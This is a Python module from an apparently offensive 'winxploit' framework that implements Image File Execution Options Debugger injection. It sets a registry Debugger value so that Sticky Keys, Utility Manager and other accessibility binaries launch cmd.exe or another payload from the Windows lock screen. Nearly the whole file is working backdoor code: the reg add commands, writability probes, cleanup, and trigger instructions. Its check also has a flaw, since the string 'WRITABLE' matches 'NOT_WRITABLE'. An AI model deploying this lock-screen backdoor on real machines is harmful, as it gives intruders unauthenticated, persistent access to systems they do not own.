"""
winxploit.modules.escalation.registry.ifeo - Image File Execution Options Injection
====================================================================================

Exploits the Windows *Image File Execution Options* (IFEO) ``Debugger``
registry value.  When a ``Debugger`` value is set for a target executable
under ``HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File
Execution Options\\<target.exe>``, Windows launches the debugger process
instead of the target whenever the target is executed.

Classic targets are accessibility binaries that can be launched from the
Windows lock screen (no authentication required):

- ``sethc.exe`` (Sticky Keys -- triggered by pressing Shift 5 times)
- ``utilman.exe`` (Utility Manager -- triggered by Win+U)
- ``narrator.exe`` (Narrator)
- ``magnify.exe`` (Magnifier)
- ``osk.exe`` (On-Screen Keyboard)

MITRE ATT&CK: T1546.012 (Event Triggered Execution: Image File Execution Options Injection)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import get_reg_value, sanitize_command_arg

_IFEO_BASE_KEY = (
    r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion"
    r"\Image File Execution Options"
)

# Accessibility binaries that can be invoked from the lock screen
_ACCESSIBILITY_TARGETS = {
    "sethc": {
        "binary": "sethc.exe",
        "description": "Sticky Keys (Shift x5 at lock screen)",
    },
    "utilman": {
        "binary": "utilman.exe",
        "description": "Utility Manager (Win+U at lock screen)",
    },
    "narrator": {
        "binary": "narrator.exe",
        "description": "Narrator accessibility tool",
    },
    "magnify": {
        "binary": "magnify.exe",
        "description": "Magnifier accessibility tool",
    },
    "osk": {
        "binary": "osk.exe",
        "description": "On-Screen Keyboard",
    },
    "displayswitch": {
        "binary": "DisplaySwitch.exe",
        "description": "Display Switch (Win+P at lock screen)",
    },
}


class IFEOInjection(BaseModule):
    """Inject a ``Debugger`` value into Image File Execution Options to
    redirect execution of accessibility binaries to an attacker-controlled
    payload.

    The attack flow:
    1. Check if the current user can write to the IFEO registry key for the
       target binary.
    2. Verify no existing ``Debugger`` value is set (or note it for cleanup).
    3. Set the ``Debugger`` value to the payload path or command.
    4. The payload will execute whenever the target binary is launched
       (e.g., from the lock screen for accessibility binaries).
    5. Cleanup removes the ``Debugger`` value.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/registry/ifeo"
    description = (
        "Inject IFEO Debugger value to redirect accessibility binary "
        "execution to an attacker-controlled payload"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1546/012/",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#image-file-execution-options",
        "https://docs.microsoft.com/en-us/previous-versions/windows/desktop/xperf/image-file-execution-options",
        "https://blog.malwarebytes.com/101/2015/12/an-introduction-to-image-file-execution-options/",
    ]
    mitre_attack = ["T1546.012"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Registry modification (IFEO Debugger value)",
        "Process creation (reg.exe)",
        "Potentially suspicious Debugger key in IFEO",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _target_binary: str = ""
    _ifeo_key: str = ""
    _original_debugger: str = ""
    _debugger_existed: bool = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_BINARY",
            description="Accessibility binary to target for IFEO injection",
            option_type=OptionType.ENUM,
            required=True,
            default="sethc",
            choices=list(_ACCESSIBILITY_TARGETS.keys()),
        )
        self.register_option(
            name="PAYLOAD_PATH",
            description=(
                "Path to the payload binary on the target system "
                "(e.g. C:\\Windows\\System32\\cmd.exe)"
            ),
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description=(
                "Command to set as the Debugger value "
                "(used when PAYLOAD_PATH is empty)"
            ),
            option_type=OptionType.STRING,
            required=False,
            default="C:\\Windows\\System32\\cmd.exe",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive probe: verify IFEO key is writable and check
        for existing Debugger values on accessibility binaries."""
        try:
            target_name = self.get_option("TARGET_BINARY")
            target_info = _ACCESSIBILITY_TARGETS.get(target_name)
            if not target_info:
                return CheckResult.not_vulnerable(
                    details=f"Unknown target binary: {target_name}"
                )

            binary_name = target_info["binary"]
            ifeo_key = f"{_IFEO_BASE_KEY}\\{binary_name}"

            # Check if we can write to the IFEO key
            writable = await self._check_ifeo_writable(session, ifeo_key)
            if not writable:
                return CheckResult.not_vulnerable(
                    details=(
                        f"Cannot write to IFEO key for {binary_name}; "
                        "administrative privileges may be required"
                    )
                )

            # Check for existing Debugger value
            existing = await self._get_debugger_value(session, ifeo_key)

            details_parts = [
                f"IFEO key for {binary_name} is writable",
                f"({target_info['description']})",
            ]
            if existing:
                details_parts.append(
                    f"WARNING: Existing Debugger value: {existing}"
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=" ".join(details_parts),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the IFEO injection attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        try:
            target_name = self.get_option("TARGET_BINARY")
            payload_path = self.get_option("PAYLOAD_PATH")
            command = self.get_option("COMMAND")

            # Sanitize user-supplied inputs to prevent command injection
            if payload_path:
                try:
                    payload_path = sanitize_command_arg(payload_path)
                except ValueError as exc:
                    return ModuleResult.failure(
                        error=f"Invalid PAYLOAD_PATH value: {exc}",
                        output="\n".join(output_lines),
                    )
            if command:
                try:
                    command = sanitize_command_arg(command)
                except ValueError as exc:
                    return ModuleResult.failure(
                        error=f"Invalid COMMAND value: {exc}",
                        output="\n".join(output_lines),
                    )

            target_info = _ACCESSIBILITY_TARGETS.get(target_name)
            if not target_info:
                return ModuleResult.failure(
                    error=f"Unknown target binary: {target_name}"
                )

            binary_name = target_info["binary"]
            ifeo_key = f"{_IFEO_BASE_KEY}\\{binary_name}"
            self._target_binary = binary_name
            self._ifeo_key = ifeo_key

            output_lines.append(
                f"[*] Target: {binary_name} ({target_info['description']})"
            )
            output_lines.append(f"[*] IFEO key: {ifeo_key}")

            # -- Verify IFEO key is writable ------------------------------------
            writable = await self._check_ifeo_writable(session, ifeo_key)
            if not writable:
                return ModuleResult.failure(
                    error=(
                        f"IFEO key for {binary_name} is not writable; "
                        "administrative privileges may be required"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] IFEO key is writable")

            # -- Check for existing Debugger value ------------------------------
            existing = await self._get_debugger_value(session, ifeo_key)
            if existing:
                self._original_debugger = existing
                self._debugger_existed = True
                output_lines.append(
                    f"[!] Existing Debugger value found: {existing}"
                )
                output_lines.append("[*] Will overwrite (original saved for cleanup)")
            else:
                output_lines.append("[*] No existing Debugger value")

            # -- Determine payload -----------------------------------------------
            debugger_value = payload_path if payload_path else command
            if not debugger_value:
                return ModuleResult.failure(
                    error="No payload specified; set PAYLOAD_PATH or COMMAND",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[*] Setting Debugger to: {debugger_value}")

            # -- Set the Debugger value ------------------------------------------
            set_cmd = (
                f'reg add "{ifeo_key}" /v Debugger '
                f'/t REG_SZ /d "{debugger_value}" /f'
            )
            result = await self._exec(session, set_cmd)
            if result[2] != 0:
                return ModuleResult.failure(
                    error=(
                        f"Failed to set Debugger value: "
                        f"{result[1] or result[0]}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Debugger value set successfully")

            cleanup_cmd: str
            if self._debugger_existed:
                cleanup_cmd = (
                    f'reg add "{ifeo_key}" /v Debugger '
                    f'/t REG_SZ /d "{self._original_debugger}" /f'
                )
            else:
                cleanup_cmd = f'reg delete "{ifeo_key}" /v Debugger /f'

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=f"{ifeo_key}\\Debugger",
                    action=(
                        ArtifactAction.MODIFIED
                        if self._debugger_existed
                        else ArtifactAction.CREATED
                    ),
                    cleanup_command=cleanup_cmd,
                    description=(
                        f"IFEO Debugger injection for {binary_name}: "
                        f"'{debugger_value}'"
                    ),
                )
            )

            # -- Verify the value was set ----------------------------------------
            verify = await self._get_debugger_value(session, ifeo_key)
            output_lines.append(f"[*] Verified Debugger value: {verify}")

            # -- Provide trigger instructions ------------------------------------
            output_lines.append("")
            output_lines.append("=" * 50)
            output_lines.append("  TRIGGER INSTRUCTIONS")
            output_lines.append("=" * 50)

            match target_name:
                case "sethc":
                    output_lines.append(
                        "  Press SHIFT 5 times rapidly at the lock screen"
                    )
                case "utilman":
                    output_lines.append(
                        "  Press Win+U at the lock screen"
                    )
                case "narrator":
                    output_lines.append(
                        "  Launch Narrator from Ease of Access menu"
                    )
                case "magnify":
                    output_lines.append(
                        "  Launch Magnifier from Ease of Access menu"
                    )
                case "osk":
                    output_lines.append(
                        "  Launch On-Screen Keyboard from Ease of Access menu"
                    )
                case "displayswitch":
                    output_lines.append(
                        "  Press Win+P at the lock screen"
                    )
                case _:
                    output_lines.append(
                        f"  Launch {binary_name} to trigger the payload"
                    )

            output_lines.append("=" * 50)
            output_lines.append("[+] IFEO injection complete")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"IFEO injection failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target_binary": self._target_binary,
                "ifeo_key": self._ifeo_key,
                "debugger_value": debugger_value,
                "original_debugger": self._original_debugger,
                "trigger": target_info["description"],
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1546.012"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove or restore the Debugger IFEO value."""
        if not self._ifeo_key:
            return False

        try:
            if self._debugger_existed and self._original_debugger:
                # Restore original value
                cmd = (
                    f'reg add "{self._ifeo_key}" /v Debugger '
                    f'/t REG_SZ /d "{self._original_debugger}" /f'
                )
            else:
                # Remove the value entirely
                cmd = f'reg delete "{self._ifeo_key}" /v Debugger /f'

            result = await self._exec(session, cmd)

            # Also try to remove the key if it was empty before
            if not self._debugger_existed:
                await self._exec(
                    session, f'reg delete "{self._ifeo_key}" /f'
                )

            return result[2] == 0
        except Exception:
            return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_ifeo_writable(
        self, session: Any, ifeo_key: str
    ) -> bool:
        """Check if the IFEO registry key is writable by the current user.

        Uses a PowerShell ACL query first for a non-destructive check, then
        falls back to a test-write approach if PowerShell is unavailable.
        """
        # Convert HKLM short form to full registry path for PowerShell
        ps_key = ifeo_key.replace(
            r"HKLM\SOFTWARE",
            "HKEY_LOCAL_MACHINE\\SOFTWARE",
        )
        ps_cmd = (
            f'powershell -NoProfile -Command "'
            f"try {{ "
            f"$acl = Get-Acl 'Registry::{ps_key}';"
            f"$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name;"
            f"$rules = $acl.Access | Where-Object {{ "
            f"($_.IdentityReference -like '*Users*' -or "
            f"$_.IdentityReference -like '*Everyone*' -or "
            f"$_.IdentityReference -like '*Authenticated*' -or "
            f"$_.IdentityReference -eq $user) -and "
            f"($_.RegistryRights -band "
            f"[System.Security.AccessControl.RegistryRights]::SetValue) }};"
            f'if ($rules) {{ Write-Output "WRITABLE" }} '
            f'else {{ Write-Output "NOT_WRITABLE" }}'
            f" }} catch {{ Write-Output 'ERROR' }}"
            f'"'
        )
        stdout, _, rc = await self._exec(session, ps_cmd)
        if rc == 0 and "WRITABLE" in stdout:
            return True
        if rc == 0 and "NOT_WRITABLE" in stdout:
            return False

        # Fallback: test-write approach
        # First try to query the key to see if it exists
        await self._exec(
            session, f'reg query "{ifeo_key}" 2>nul'
        )

        # Try to add a test value
        test_name = "__winxploit_ifeo_test__"
        add_result = await self._exec(
            session,
            f'reg add "{ifeo_key}" /v "{test_name}" /t REG_SZ /d "test" /f',
        )
        if add_result[2] != 0:
            return False

        # Clean up test value
        await self._exec(
            session,
            f'reg delete "{ifeo_key}" /v "{test_name}" /f',
        )

        return True

    async def _get_debugger_value(
        self, session: Any, ifeo_key: str
    ) -> str:
        """Read the current Debugger value from an IFEO key.

        Uses the locale-aware ``get_reg_value`` helper to parse the
        ``reg query`` output correctly across non-English Windows.

        Returns the value string, or empty string if not set.
        """
        stdout, _, rc = await self._exec(
            session, f'reg query "{ifeo_key}" /v Debugger'
        )
        if rc != 0 or not stdout:
            return ""

        return get_reg_value(stdout, "Debugger") or ""
